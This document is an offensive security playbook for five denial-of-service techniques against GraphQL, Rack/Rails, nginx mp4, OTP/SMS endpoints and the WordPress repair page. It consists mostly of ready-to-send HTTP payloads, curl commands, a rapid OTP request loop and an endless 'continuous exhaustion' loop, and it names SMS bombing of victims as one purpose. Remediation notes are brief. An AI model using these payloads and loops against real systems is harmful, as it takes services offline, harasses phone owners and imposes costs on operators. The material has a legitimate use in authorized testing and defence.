# DoS Techniques: GraphQL Circular Introspection, HTTP Range Amplification, nginx MP4 Module Crash, OTP Rate Limiting Bypass, WordPress Repair Endpoint

Five DoS technique classes: GraphQL introspection amplification, HTTP Range response amplification (CVE-2024-26141), nginx mp4 module buffer over-read crash (CVE-2024-7347), OTP/SMS flooding via missing rate limiting, and unauthenticated WordPress database repair endpoint abuse.

---

## Overview

Each technique causes server to consume disproportionate resources — CPU, memory, I/O, bandwidth, or financial cost — relative to attacker's request cost.

---

## Indicators of Vulnerability

- GraphQL endpoint returns introspection data with no depth or complexity limits
- Application serves static files and accepts `Range` headers using Rack >= 1.3.0 (Ruby/Rails)
- nginx compiled with `ngx_http_mp4_module` and `mp4` directive in `location` block serving user-supplied files
- OTP/SMS endpoint has no `Retry-After` or `X-RateLimit-*` headers and accepts repeated requests
- WordPress `WP_ALLOW_REPAIR` is `true` and `/wp-admin/maint/repair.php` returns 200 without authentication

---

## Technique 1: GraphQL Circular Introspection Depth Amplification

### Exploitation Methodology

GraphQL introspection allows `__schema` and `__type` queries. Without depth limit, attacker nests in circular pattern: `__schema` → `types` → `fields` → `type` → `fields` → ... — exponentially expanding type graph traversal.

Each nesting level multiplies response size. 5-level deep query can generate several MB of JSON with several seconds of processing time. No auth required; bypasses CDN DDoS mitigations — single valid HTTP POST.

1. Confirm introspection enabled: `{ __schema { types { name } } }`
2. Confirm no depth limit by adding one nesting level; measure response size growth
3. Escalate nesting until response time/size impractical to serve

### Example Requests and Responses

```http
POST /graphql HTTP/2
Host: target.example.com
Content-Type: application/json

{"operationName":null,"variables":{},"query":"query {\r\n __schema {\r\n types { \r\n fields {\r\n type {\r\n fields {\r\n type { \r\n fields {\r\n type {\r\n fields {\r\n name\r\n}\r\n}\r\n}\r\n}\r\n}\r\n}\r\n}\r\n}\r\n}\r\n}"}
```

**Confirmation (minimal depth):**

```http
POST /graphql HTTP/2
Host: target.example.com
Content-Type: application/json

{"query":"{ __schema { types { fields { type { name } } } } }"}
```

**Remediation:** Apollo: `graphql-depth-limit` middleware; graphql-ruby: `max_depth`; disable introspection in production; set query complexity budgets and per-request timeouts.

---

## Technique 2: HTTP Range Header Multipart Amplification

### Exploitation Methodology

Rack's `byte_ranges` parser in versions >= 1.3.0 doesn't limit number or size of ranges. Crafted multipart-range request causes Rack to construct response many times larger than underlying file.

Affects all applications using `Rack::File` middleware or `Rack::Utils.byte_ranges`, including all Rails apps on affected Rack versions.

1. Identify endpoints serving static files
2. Send `Range` header with many overlapping or maximally-sized ranges
3. Observe response body significantly larger than file
4. Repeat rapidly to exhaust bandwidth or memory

### Example Requests and Responses

```http
GET /assets/application.js HTTP/1.1
Host: target.example.com
Range: bytes=0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-,0-
```

**Detection — check Rack version:**

```bash
bundle exec gem list rack
# Rack >= 1.3.0 and < 3.0.9.1 (or < 2.2.8.1 on 2.x) is vulnerable
```

**Detection — test amplification ratio:**

```bash
curl -s -o /dev/null -w "%{size_download}" https://target.example.com/assets/app.js
curl -s -o /dev/null -w "%{size_download}" -H "Range: bytes=0-,0-,0-,0-,0-,0-,0-,0-,0-,0-" https://target.example.com/assets/app.js
# Significant size_download difference confirms amplification
```

---

## Technique 3: nginx mp4 Module Buffer Over-read

### Exploitation Methodology

nginx's `ngx_http_mp4_module` parses MP4 container metadata before streaming for `start=` time-offset requests. Malformed MP4 with manipulated atom size/offset causes buffer over-read, corrupting memory and crashing worker. Repeated requests exhaust worker pool.

Preconditions:
1. nginx compiled with `ngx_http_mp4_module`
2. `mp4` directive in `location` block
3. Attacker can supply MP4 files nginx will process

### Example Requests and Responses

```bash
# Check module compiled in
nginx -V 2>&1 | grep mp4

# Check config
grep -r "mp4;" /etc/nginx/
```

**Vulnerable config:**
```nginx
location /video/ {
    mp4;
    mp4_buffer_size  1m;
    mp4_max_buffer_size 5m;
}
```

**Exploit:**
```bash
# start= triggers mp4 module atom parsing
curl -s "https://target.example.com/video/malformed.mp4?start=0" > /dev/null
# Worker crash produces 502 on next request to that worker
```

---

## Technique 4: OTP/SMS Rate Limit Bypass

### Exploitation Methodology

OTP dispatch endpoints without server-side rate limiting allow unlimited OTP messages. Purposes: SMS bombing victim, cost amplification against service provider, account lockout via failed OTP + N-failure lockout.

1. Capture OTP request in Caido by initiating auth
2. Send to Caido Automate
3. Set payload type to "Null payloads" with high count (100+)
4. Launch — each iteration triggers fresh OTP dispatch

### Example Requests and Responses

```http
POST /api/auth/otp/send HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"phone_number":"+15550001234"}
```

**Expected rate-limited response (patched):**

```http
HTTP/1.1 429 Too Many Requests
Retry-After: 600
X-RateLimit-Limit: 5
X-RateLimit-Remaining: 0

{"error":"Too many OTP requests. Please wait before requesting another code."}
```

**Rate limit check:**

```bash
for i in $(seq 1 10); do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST https://target.example.com/api/auth/otp/send \
    -H "Content-Type: application/json" \
    -d '{"phone_number":"+15550001234"}'
done
# All 200s with no 429 confirms absent rate limiting
```

---

## Technique 5: Unauthenticated Admin Endpoint Access (WordPress)

### Exploitation Methodology

When `WP_ALLOW_REPAIR` is `true` in `wp-config.php`, `/wp-admin/maint/repair.php` becomes publicly accessible. `?repair=1` triggers "Repair Database"; `?repair=2` triggers "Repair and Optimize Database" (more resource-intensive, table locks).

### Example Requests and Responses

```bash
# Check endpoint accessibility without auth
curl -s -o /dev/null -w "%{http_code}" https://target.example.com/wp-admin/maint/repair.php
# 200 = WP_ALLOW_REPAIR enabled; normal admin pages return 302 to wp-login.php

# Trigger repair (moderate)
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/wp-admin/maint/repair.php?repair=1"

# Trigger repair + optimize (higher impact — table locks, full scans)
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/wp-admin/maint/repair.php?repair=2"

# Continuous exhaustion
while true; do
  curl -s "https://target.example.com/wp-admin/maint/repair.php?repair=2" > /dev/null
done
```

```php
// wp-config.php indicator
define('WP_ALLOW_REPAIR', true);
```

---

## Validation and Impact Demonstration

**GraphQL:** CONFIRM: `{ __schema { types { name } } }` returns type data. EXPLOIT: add nesting levels, measure superlinear response growth. POC: timing at 4/5/6 nesting levels showing multiplicative output.
**HTTP Range:** CONFIRM: `Range: bytes=0-,0-` → 206 with two copies of resource. EXPLOIT: increase ranges, observe linear Content-Length scaling. POC: 100 KB file returning 10 MB for 100-range request = 100x amplification.
**nginx MP4:** CONFIRM: `nginx -V | grep mp4` + check config for `mp4;` directive. EXPLOIT: malformed MP4 + `?start=0`. POC: nginx error log showing `worker process exited on signal 11` + 502 responses.
**OTP:** CONFIRM: 5 rapid requests all return 200 with no 429 and no `Retry-After`. EXPLOIT: Caido Automate null payloads × 100. POC: 100 successful dispatches in seconds.
**WordPress:** CONFIRM: `curl -w "%{http_code}" .../repair.php` returns 200. EXPLOIT: `/repair.php?repair=2` returns repair output without login. POC: unauthenticated 200 with repair HTML; site unavailability or elevated DB CPU during loop.

---

## Key Takeaways

| Technique | Auth Required | Single Request? | Impact Layer |
|-----------|---------------|-----------------|--------------|
| GraphQL circular introspection depth amplification | No | Yes | CPU / memory |
| HTTP Range header response amplification (CVE-2024-26141) | No | Yes | Bandwidth / memory |
| nginx mp4 module buffer over-read worker crash (CVE-2024-7347) | No | Yes | Process availability |
| OTP/SMS flooding via missing rate limit | Partial (phone/email only) | No | Cost / account availability |
| Unauthenticated admin endpoint (CWE-306 + CWE-400) | No | No | Database / I/O |

- No-auth, single-request DoS is highest-impact class. GraphQL, Range, and nginx mp4 all fit — trivial to automate, resistant to token-based mitigations.
- GraphQL depth limits are not default. Introspection typically left on in production. Circular type graph is inherent to GraphQL's type system.
- Amplification factors matter more than request volume — Range and GraphQL slip under volumetric detection thresholds.
- Configuration flags left in production create unauthenticated attack surfaces. `WP_ALLOW_REPAIR` is CWE-306 condition when left enabled.
- OTP flooding has dual impact: harassment + financial cost to operator + account lockout potential.
- CVE-2024-26141 (Rack) and CVE-2024-7347 (nginx) affect entire ecosystems — version fingerprinting middleware is high-yield DoS enumeration step.
